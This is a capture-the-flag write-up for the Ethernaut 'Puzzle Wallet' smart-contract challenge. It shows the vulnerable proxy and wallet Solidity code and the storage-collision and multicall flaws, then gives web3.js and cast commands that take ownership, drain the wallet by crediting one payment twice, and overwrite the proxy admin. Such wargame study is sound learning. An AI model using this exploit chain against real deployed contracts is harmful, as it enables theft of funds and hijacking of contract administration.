#  Puzzle Wallet
What: You'll need to hijack this wallet to become the admin of the proxy.

Things that might help:
- Understanding how delegatecall works and how msg.sender and msg.value behaves when performing one.
- Knowing about proxy patterns and the way they handle storage variables.

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "../helpers/UpgradeableProxy-08.sol";

contract PuzzleProxy is UpgradeableProxy {
    address public pendingAdmin;
    address public admin;

    constructor(address _admin, address _implementation, bytes memory _initData)
        UpgradeableProxy(_implementation, _initData)
    {
        admin = _admin;
    }

    modifier onlyAdmin() {
        require(msg.sender == admin, "Caller is not the admin");
        _;
    }

    function proposeNewAdmin(address _newAdmin) external {
        pendingAdmin = _newAdmin;
    }

    function approveNewAdmin(address _expectedAdmin) external onlyAdmin {
        require(pendingAdmin == _expectedAdmin, "Expected new admin by the current admin is not the pending admin");
        admin = pendingAdmin;
    }

    function upgradeTo(address _newImplementation) external onlyAdmin {
        _upgradeTo(_newImplementation);
    }
}

contract PuzzleWallet {
    address public owner;
    uint256 public maxBalance;
    mapping(address => bool) public whitelisted;
    mapping(address => uint256) public balances;

    function init(uint256 _maxBalance) public {
        require(maxBalance == 0, "Already initialized");
        maxBalance = _maxBalance;
        owner = msg.sender;
    }

    modifier onlyWhitelisted() {
        require(whitelisted[msg.sender], "Not whitelisted");
        _;
    }

    function setMaxBalance(uint256 _maxBalance) external onlyWhitelisted {
        require(address(this).balance == 0, "Contract balance is not 0");
        maxBalance = _maxBalance;
    }

    function addToWhitelist(address addr) external {
        require(msg.sender == owner, "Not the owner");
        whitelisted[addr] = true;
    }

    function deposit() external payable onlyWhitelisted {
        require(address(this).balance <= maxBalance, "Max balance reached");
        balances[msg.sender] += msg.value;
    }

    function execute(address to, uint256 value, bytes calldata data) external payable onlyWhitelisted {
        require(balances[msg.sender] >= value, "Insufficient balance");
        balances[msg.sender] -= value;
        (bool success,) = to.call{value: value}(data);
        require(success, "Execution failed");
    }

    function multicall(bytes[] calldata data) external payable onlyWhitelisted {
        bool depositCalled = false;
        for (uint256 i = 0; i < data.length; i++) {
            bytes memory _data = data[i];
            bytes4 selector;
            assembly {
                selector := mload(add(_data, 32))
            }
            if (selector == this.deposit.selector) {
                require(!depositCalled, "Deposit can only be called once");
                // Protect against reusing msg.value
                depositCalled = true;
            }
            (bool success,) = address(this).delegatecall(data[i]);
            require(success, "Error while delegating call");
        }
    }
}

```


## Solution
Findings:
- [implementation] and [proxy] have different storage slots
  - [proxy] pendingAdmin = [implementation] owner
  - [proxy] `proposeNewAdmin` can be call by everyone to set the `pendingAdmin`
  - [implementation] `setMaxBalance` can be call by everyone to set [proxy] `admin`
- [problem]: contract address has no proxy method, only implementation's method
- [implementation]: not guarded by nonReentrant
  - we can trick contract by using double multicall
  - chained call (msg.value & msg.sender) allow us to call deposit twice with 1 payment

Solutions
- get abi to call proposeNewAdmin from remix AI
- set proxy method
  ```javascript
    const addr = await contract.address
    const proxy = await new web3.eth.Contract(abi, addr)
  ```
- be the owner of wallet
  ```javascript
    await proxy.methods.proposeNewAdmin("0x405A10A6c4b207946d81a541DAdc76586719390d").send({from: player })
    // scs
    await contract.owner()
  ```
- whitelist player
  ```javascript
    await contract.addToWhitelist(player)
    // check = true
    await contract.whitelisted(player) 

  ```
- drain the wallet to enable setMaxBalance
    - call multicall to trick contract
    - arr 0, call deposit
    - arr 1, call multical[deposit] -- count as twice
    
  ```javascript
    // 1. Get the selector for deposit
    const depositData = web3.eth.abi.encodeFunctionCall({
        name: 'deposit',
        type: 'function',
        inputs: []
    }, [])

    // 2. Wrap in a multicall array to trick the contract
    const multicallInner = [depositData]

    // 3. Encode the INNER multicall using the web3 ABI coder
    const encodedInnerMulticall = web3.eth.abi.encodeFunctionCall({
        name: 'multicall',
        type: 'function',
        inputs: [{
            type: 'bytes[]',
            name: 'data'
        }]
    }, [multicallInner])

    // 4. Combine them for the final attack payload
    const finalData = [depositData, encodedInnerMulticall]

    // 5. Send the transaction
    let contractBalance = await web3.eth.getBalance(instance)
    await contract.multicall(finalData, {from: player, value: contractBalance})

    // 6. Drain it
    contractBalance = await web3.eth.getBalance(instance);
    // This should now succeed without a warning
    await contract.execute(player, contractBalance, "0x");
  ```

- become the admin
  - cast player address to uint256
    - output: 367383926945494372424579289712561073336773851405
    ```bashrc
      cast to-dec 0x405A10A6c4b207946d81a541DAdc76586719390d
    ```
  - [implementation] call `setMaxBalance(uint256(player))` 
    ```javascript
      await contract.setMaxBalance("367383926945494372424579289712561073336773851405")
      // check
      await proxy.methods.admin().call()
    ```